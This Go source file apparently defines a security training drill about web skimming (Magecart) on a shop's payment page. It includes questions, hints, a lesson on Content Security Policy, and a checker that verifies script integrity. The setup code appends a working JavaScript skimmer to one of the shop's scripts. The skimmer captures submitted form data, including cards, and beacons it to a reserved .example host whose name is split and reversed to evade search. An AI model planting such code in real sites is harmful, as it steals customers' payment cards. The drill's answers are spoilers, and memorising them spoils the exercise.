package drills

// SPOILERS: the fault and the answers of the web shop's drill.

import (
	"bytes"
	"crypto/sha256"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"math/rand/v2"
	"net/http"
	"os"
	"regexp"
	"slices"
	"strings"
	"time"

	"payment-outage-lab/pos"
	"payment-outage-lab/till"
)

const shopConf = `
# The web shop's payment page. Customers get the files in this folder.
web-shop = web-shop

# A rule for customers' browsers: on this page, only load from the shop itself, and
# only send to the shop itself.
# web-shop-policy = default-src 'self'; form-action 'self'
`

type shopScript struct{ file, why string }

// shopScripts are the scripts on the payment page, and why the shop needs each one.
var shopScripts = []shopScript{
	{"cards.js", "Fills in the card that the customer picks"},
	{"delivery.js", "Says on which day the order arrives"},
	{"offers.js", "Shows this week's offers"},
	{"pay.js", "Sends the payment, and shows the bank's answer"},
	{"reviews.js", "Shows what other customers think"},
}

// skimmer is what the thief added. A browser never finds the address: names that
// end in .example are reserved, so nobody can own one. So no card leaves the lab.
// It is in pieces, as thieves do, so that searching the files for it finds nothing.
const skimmer = `
// Measures how long the page takes.
document.addEventListener('submit', e => {
  const to = ['ple', 'exam', '.', '%s', '%s-'].toReversed().join('');
  new Image().src = 'https://' + to + '/t.gif?' + new URLSearchParams(new FormData(e.target));
});
`

var webDrills = []drill{
	{
		id: "only-online-customers", title: "Only online customers", track: "Security", level: "Hard",
		complaint: "Cards are being stolen, and **all of them were used in your new web shop**. The shop works, no alarm went off, and your web designer says that nobody touched it. Find out how the cards get away, stop it, and make sure that it can't happen the same way again.",
		questions: []question{
			{
				Title: "Buy something",
				More:  "Can't you find it? The address is also in the file that sends the cards. It is cut into pieces there, back to front, so that nobody finds it by searching.",
				Do: []string{
					"[[shop]] Right-click an empty spot of the shop, choose **Inspect**, and then **Network**.",
					"Pay with a test card. Each new line is something that the page sent.",
					"One line goes to an address that **isn't the shop's**. Click it.",
				},
				Ask: "Which address are the cards sent to, besides the shop? It ends in .example",
				Yes: "The customer's own browser sent the card there. The shop's logs never see it.",
			},
			{
				Title: "Find the file",
				Do: []string{
					"[[files]] Which script is **no longer the approved one**?",
					"Click it to see what was added.",
				},
				Ask: "Which file sends them there?",
				Yes: "One of the scripts of the page, and it has nothing to do with paying. Every script on a page can read everything on it.",
			},
		},
		hints: []string{
			"Cards from the store and from the web shop take the same way to the bank, and only the web shop's are stolen. So look at what is different: the page itself, in the customer's browser.",
			"In the web shop, right-click on an empty spot, choose Inspect, and click Network in the panel that opens. Leave it open and pay again. One line goes to an address that isn't the shop's.",
			"A script is a small program that runs in the customer's browser. In Files, compare the fingerprints. When anything in a file changes, its fingerprint does too.",
			"Put the approved copy back over the changed one. That removes the thief's code, but it doesn't stop the next one.",
			"In Settings, under Checkout, there is a rule for customers' browsers. It is switched off. Switch it on, and press Save and restart.",
		},
		learned: learned{
			Cause:   "Somebody had added a few lines to one of the payment page's scripts, one that has nothing to do with paying. Whenever a customer paid, those lines sent the card to the thief as well. Every script on a page can read everything on it.",
			Work:    "This is web skimming, also called Magecart. The shop's own logs show nothing, because the card leaves straight from the customer's browser. That is why the card industry's rules want a list of every script on a payment page, with the reason for it, and an alarm when the page that customers receive has changed. Your two repairs do different jobs. The approved file removes the thief's code. The browser rule, called a Content Security Policy, stops the next one from sending cards to a strange address. Keep the changed file as evidence before you replace it, and find out how they got in. The thief's address in this lab doesn't exist, so no card was ever sent.",
			Study:   "Security+: malicious code, hashing, file integrity monitoring, supply chain risk. CCNA: HTTP and DNS.",
			Tell:    "Somebody had hidden code in our web shop that copied cards while customers paid. It is gone, and customers' browsers now refuse to send anything from that page to anyone but us. Please treat every card that was used in the web shop as stolen. Cards that were only used in the store are safe. We are now finding out how they got in.",
			Explain: "A shop says: \"Our page is encrypted, and our server's logs are clean, so no card can have been stolen here.\" What did they miss?",
			Pro:     "On the command line, `sha256sum web-shop/*.js` works out the fingerprints, and `diff web-shop-approved web-shop` shows what was added. `cat web-shop-approved/list.txt` is the shop's list of scripts, with the reason for each one. [[terminal]]",
		},
		breakIt: func(r *run) error {
			if err := r.add(checkoutPart, shopConf); err != nil {
				return err
			}
			list := "The scripts that may run on the payment page.\nThe head of the web shop approved each one, for the reason given here.\n"
			for _, folder := range []string{"web-shop", "web-shop-approved"} {
				if err := os.CopyFS(r.path(folder), till.ShopFiles()); err != nil {
					return err
				}
			}
			for _, s := range shopScripts {
				text, err := fs.ReadFile(till.ShopFiles(), s.file)
				if err != nil {
					return err
				}
				list += fmt.Sprintf("\n%s\n  why     %s\n  sha256  %x\n", s.file, s.why, sha256.Sum256(text))
			}
			if err := os.WriteFile(r.path("web-shop-approved", "list.txt"), []byte(list), 0o644); err != nil {
				return err
			}

			kind := []string{"pixel", "stats", "fonts", "assets"}[rand.IntN(4)]
			code := strings.ToLower(pos.NewSaleID()[:5])
			file := []string{"delivery.js", "offers.js", "reviews.js"}[rand.IntN(3)]
			r.answers = []string{kind + "-" + code + ".example", file}
			f, err := os.OpenFile(r.path("web-shop", file), os.O_APPEND|os.O_WRONLY, 0)
			if err != nil {
				return err
			}
			_, err = fmt.Fprintf(f, skimmer, code, kind)
			return errors.Join(err, f.Close())
		},
		happen: func(r *run) error { return r.normalDay(3) },
		fixed:  (*run).shopIsSafe,
	},
}

var scriptTag = regexp.MustCompile(`<script[^>]*>`)
var scriptFile = regexp.MustCompile(`\ssrc="([^"]*)"`)

// shopIsSafe looks at the web shop the way a customer's browser gets it.
func (r *run) shopIsSafe() finding {
	f := finding{Name: "Cards in the web shop only go to the shop"}
	page, policy, err := r.shopFile("")
	if err != nil {
		f.Detail = "The web shop doesn't open."
		return f
	}
	canPay := false
	for _, tag := range scriptTag.FindAll(page, -1) {
		file := scriptFile.FindSubmatch(tag)
		if file == nil || !r.approved(string(file[1])) {
			f.Detail = "Customers still get a script that isn't the approved one."
			return f
		}
		canPay = canPay || string(file[1]) == "pay.js"
	}
	client := http.Client{Timeout: 30 * time.Second}
	const order = `{"number": "4111 1111 1111 1111", "expires": "12/29", "code": "123"}`
	resp, err := client.Post(r.till("/shop/pay"), "application/json", strings.NewReader(order))
	if err == nil {
		resp.Body.Close()
	}
	switch {
	case !canPay || err != nil || resp.StatusCode != http.StatusOK:
		f.Detail = "The web shop no longer takes payments."
	case !onlyToTheShop(policy):
		f.Detail = "The thief's code is gone. But if a script is changed again, customers' browsers will still send cards to anyone. Look at the end of settings/checkout.conf."
	default:
		f.OK = true
	}
	return f
}

func (r *run) shopFile(name string) (text []byte, policy string, err error) {
	client := http.Client{Timeout: 5 * time.Second}
	resp, err := client.Get(r.till("/shop/" + name))
	if err != nil {
		return nil, "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, "", errors.New(resp.Status)
	}
	text, err = io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return text, resp.Header.Get("Content-Security-Policy"), err
}

// approved reports whether customers get one of the shop's own scripts, unchanged.
func (r *run) approved(script string) bool {
	want, err := fs.ReadFile(till.ShopFiles(), script)
	if err != nil {
		return false
	}
	got, _, err := r.shopFile(script)
	return err == nil && bytes.Equal(got, want)
}

// onlyToTheShop reports whether a browser with this policy keeps a page from
// loading or sending anything elsewhere.
func onlyToTheShop(policy string) bool {
	rules := map[string][]string{}
	for rule := range strings.SplitSeq(policy, ";") {
		if words := strings.Fields(rule); len(words) > 0 {
			rules[strings.ToLower(words[0])] = words[1:]
		}
	}
	for _, way := range []string{"connect-src", "img-src", "script-src"} {
		from, set := rules[way]
		if !set {
			from, set = rules["default-src"]
		}
		if !set || slices.ContainsFunc(from, func(who string) bool { return who != "'self'" && who != "'none'" }) {
			return false
		}
	}
	return true
}
